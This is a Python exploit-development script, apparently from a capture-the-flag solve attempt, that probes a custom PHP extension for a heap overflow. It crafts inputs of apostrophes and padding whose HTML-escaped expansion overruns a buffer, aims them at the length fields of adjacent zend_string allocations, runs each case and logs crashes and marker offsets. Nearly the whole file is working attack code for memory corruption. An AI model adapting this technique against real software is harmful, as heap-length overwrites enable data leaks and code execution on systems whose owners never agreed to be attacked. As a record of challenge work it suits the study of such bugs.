#!/usr/bin/env python3
from __future__ import annotations

import base64
import json
import struct
import subprocess
from pathlib import Path


ROOT = Path("/work/solve/attempt-codex-08") if Path("/work").exists() else Path(__file__).resolve().parent
CHAL_ROOT = Path("/work") if Path("/work").exists() else ROOT.parents[2]
EXT = ROOT / "work" / "55_folio_api_php81.so"
CASE = ROOT / "55_taint_case.php"
JSON_OUT = ROOT / "59_folio_write_geometry.json"
TEXT_OUT = ROOT / "59_folio_write_geometry.out"


def b64(data: bytes) -> str:
    return base64.b64encode(data).decode()


def req_size(raw_len: int) -> int:
    return (raw_len + 0x20) & ~7


def find_payload_for_output_index(index: int, wanted: bytes, max_q: int = 48, max_pad: int = 96) -> bytes | None:
    # The transform expands apostrophe to six bytes ("&#039;") and leaves "A" literal.
    for q in range(max_q + 1):
        for pad in range(max_pad + 1):
            raw_len = q + pad + len(wanted)
            prefix_out = 6 * q + pad
            if prefix_out == index:
                return b"'" * q + b"A" * pad + wanted
    return None


def run_payload(label: str, name: bytes, memo: bytes, reserve: bytes) -> dict:
    cmd = [
        "php",
        "-d",
        f"extension={EXT}",
        str(CASE),
        b64(name),
        b64(memo),
        b64(reserve),
    ]
    try:
        p = subprocess.run(cmd, cwd=str(CHAL_ROOT), stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=5)
        timed_out = False
    except subprocess.TimeoutExpired as exc:
        p = subprocess.CompletedProcess(cmd, 124, stdout=exc.stdout or b"", stderr=exc.stderr or b"timeout")
        timed_out = True
    rec = {
        "label": label,
        "returncode": p.returncode,
        "timed_out": timed_out,
        "input_lens": {"name": len(name), "memo": len(memo), "reserve": len(reserve)},
        "name_head_hex": name[:80].hex(),
        "stderr": (p.stderr or b"").decode("latin1", "replace")[:600],
        "stdout_head": (p.stdout or b"").decode("latin1", "replace")[:1200],
    }
    try:
        parsed = json.loads((p.stdout or b"").decode("utf-8", "replace"))
    except Exception:
        parsed = {}
    rec["parsed_lens"] = {}
    rec["parsed_heads"] = {}
    for field in ["name", "memo", "reserve"]:
        node = parsed.get(field) or {}
        rec["parsed_lens"][field] = node.get("len")
        b = node.get("b64")
        if b:
            try:
                data = base64.b64decode(b)
                rec["parsed_heads"][field] = data[:96].hex()
                rec[field + "_marker_offsets"] = {
                    marker.decode("ascii"): data.find(marker)
                    for marker in [b"MEMO-DATA", b"RESERVE-DATA", b"TAIL-MARK"]
                }
            except Exception as exc:
                rec["parsed_heads"][field] = "decode_error:" + repr(exc)
    return rec


def main() -> int:
    memo = b"MEMO-DATA"
    reserve = (b"RESERVE-DATA|" + b"R" * 48 + b"|TAIL-MARK").ljust(255, b" ")
    targets = []

    # With empty/small memo, the first allocation is followed by the escaped-memo
    # zend_string. Its len field is at next_chunk + 0x10, relative to the first
    # string's value pointer at req(name_len) - 8.
    for q in range(0, 49):
        for pad in range(0, 97):
            raw_len = q + pad + 2
            out_index = 6 * q + pad
            name_req = req_size(raw_len)
            memo_len_index = name_req - 8
            reserve_len_index = name_req + req_size(len(memo)) - 8
            if out_index == memo_len_index:
                targets.append(("memo_len", q, pad, raw_len, out_index, memo_len_index, reserve_len_index))
            if out_index == reserve_len_index:
                targets.append(("reserve_len", q, pad, raw_len, out_index, memo_len_index, reserve_len_index))

    selected = []
    seen = set()
    for kind in ["memo_len", "reserve_len"]:
        for row in targets:
            if row[0] != kind:
                continue
            key = (row[0], row[1], row[2])
            if key not in seen:
                selected.append(row)
                seen.add(key)
            if len([x for x in selected if x[0] == kind]) >= 5:
                break

    cases = []
    for kind, q, pad, raw_len, out_index, memo_idx, reserve_idx in selected:
        for value in [0x0000, 0x0040, 0x0100, 0x0200]:
            payload = b"'" * q + b"A" * pad + struct.pack("<H", value)
            cases.append(
                (
                    f"{kind}_q{q}_pad{pad}_v{value:04x}",
                    payload,
                    {
                        "kind": kind,
                        "q": q,
                        "pad": pad,
                        "raw_len": raw_len,
                        "output_index": out_index,
                        "memo_len_index_model": memo_idx,
                        "reserve_len_index_model": reserve_idx,
                        "value": value,
                    },
                )
            )

    results = []
    for label, payload, meta in cases:
        rec = run_payload(label, payload, memo, reserve)
        rec["target_meta"] = meta
        results.append(rec)

    summary = {
        "model": {
            "req_size": "((raw_len + 0x20) & ~7)",
            "quote_output": "&#039;",
            "memo_raw_len": len(memo),
            "reserve_raw_len": len(reserve),
        },
        "selected_targets": selected,
        "results": results,
        "survivors": [r for r in results if r["returncode"] == 0],
        "crashes": [r["label"] for r in results if r["returncode"] != 0],
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))

    lines = [
        "# folio write geometry",
        f"selected_targets={json.dumps(selected)}",
        f"case_count={len(results)} survivors={len(summary['survivors'])} crashes={len(summary['crashes'])}",
    ]
    for r in results:
        lines.append(
            f"{r['label']}: rc={r['returncode']} lens={r.get('parsed_lens')} "
            f"markers={{memo:{r.get('memo_marker_offsets')}, reserve:{r.get('reserve_marker_offsets')}}}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
